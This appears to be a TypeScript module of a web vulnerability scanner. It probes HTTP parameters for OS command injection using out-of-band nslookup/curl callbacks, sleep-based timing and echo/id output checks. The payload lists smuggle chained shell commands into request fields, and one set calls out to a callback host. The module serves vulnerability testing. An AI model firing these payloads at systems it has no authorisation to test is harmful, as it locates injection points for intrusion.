import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';
import type { OOBServer } from '../../../tools/oob-server';
import { stats, sleep } from '../shared/utils';

export interface CMDiResult {
  detected: boolean;
  technique: 'oob' | 'time' | 'inline' | 'none';
  confidence: number;
  evidence_payload: string | null;
  evidence_response: HttpResponse | null;
  notes: string[];
}

export class CommandInjectionDetector {
  constructor(
    private coordinator: RequestCoordinator,
    private agent_id: string,
    private oob: OOBServer | null = null,
  ) {}

  async detect(base: HttpRequest, param: string, baseline_value: string): Promise<CMDiResult> {
    const notes: string[] = [];

    // STEP 1: OOB 기반 (가장 신뢰도 높음)
    if (this.oob) {
      const token = this.oob.issue_token();
      const oob_payloads = [
        `; nslookup ${token.dns_domain}`,
        `| nslookup ${token.dns_domain}`,
        `\` nslookup ${token.dns_domain} \``,
        `$(nslookup ${token.dns_domain})`,
        `&& curl http://${token.dns_domain}/`,
        `|| curl http://${token.dns_domain}/`,
        `;curl%20http://${token.dns_domain}/`,
      ];
      for (const p of oob_payloads) {
        try {
          const resp = await this.send(base, param, `${baseline_value}${p}`);
          const callback = await this.oob.wait_for_callback(token.token, 8000);
          if (callback) {
            return {
              detected: true,
              technique: 'oob',
              confidence: 0.98,
              evidence_payload: p,
              evidence_response: resp,
              notes: [...notes, `OOB ${callback.protocol} 콜백 수신: ${callback.source_ip}`],
            };
          }
        } catch (err) {
          notes.push(`OOB probe 실패: ${err instanceof Error ? err.message : String(err)}`);
        }
      }
    }

    // STEP 2: Time-based
    const baseline_times: number[] = [];
    for (let i = 0; i < 3; i++) {
      try {
        const r = await this.send(base, param, baseline_value);
        baseline_times.push(r.timing_ms);
      } catch {
        baseline_times.push(0);
      }
      await sleep(200);
    }
    const { avg, stddev } = stats(baseline_times);
    const threshold = avg + 3 * Math.max(stddev, 100);

    const time_payloads = [
      '; sleep 5',
      '| sleep 5',
      '&& sleep 5',
      '`sleep 5`',
      '$(sleep 5)',
      '; ping -c 5 127.0.0.1',
    ];

    for (const p of time_payloads) {
      try {
        const resp = await this.send(base, param, `${baseline_value}${p}`, 15_000);
        if (resp.timing_ms > threshold && resp.timing_ms >= 4000) {
          return {
            detected: true,
            technique: 'time',
            confidence: 0.85,
            evidence_payload: p,
            evidence_response: resp,
            notes: [
              ...notes,
              `baseline avg=${avg.toFixed(0)}ms stddev=${stddev.toFixed(0)}ms`,
              `actual=${resp.timing_ms}ms threshold=${threshold.toFixed(0)}ms`,
            ],
          };
        }
      } catch {
        // ignore
      }
    }

    // STEP 3: Inline output (echo / id 명령)
    const inline_payloads = [
      '; echo DMASS_CMDI_MARKER',
      '| echo DMASS_CMDI_MARKER',
      '; id',
      '`id`',
      '$(id)',
    ];
    for (const p of inline_payloads) {
      try {
        const resp = await this.send(base, param, `${baseline_value}${p}`);
        if (resp.body.includes('DMASS_CMDI_MARKER') || /uid=\d+|gid=\d+/.test(resp.body)) {
          return {
            detected: true,
            technique: 'inline',
            confidence: 0.95,
            evidence_payload: p,
            evidence_response: resp,
            notes: [...notes, 'inline command output reflected'],
          };
        }
      } catch {
        // ignore
      }
    }

    return {
      detected: false,
      technique: 'none',
      confidence: 0,
      evidence_payload: null,
      evidence_response: null,
      notes,
    };
  }

  private async send(
    base: HttpRequest,
    param: string,
    value: string,
    timeout_ms?: number,
  ): Promise<HttpResponse> {
    try {
      const url = new URL(base.url);
      if (url.searchParams.has(param) || base.method === 'GET') {
        url.searchParams.set(param, value);
        return this.coordinator.execute(this.agent_id, {
          ...base,
          url: url.toString(),
          timeout_ms,
        });
      }
    } catch {
      // fallthrough
    }
    let body = base.body;
    if (body && body.trim().startsWith('{')) {
      try {
        const obj = JSON.parse(body) as Record<string, unknown>;
        obj[param] = value;
        body = JSON.stringify(obj);
      } catch {
        // ignore
      }
    } else if (body) {
      const p = new URLSearchParams(body);
      p.set(param, value);
      body = p.toString();
    } else {
      body = `${param}=${encodeURIComponent(value)}`;
    }
    return this.coordinator.execute(this.agent_id, { ...base, body, timeout_ms });
  }
}
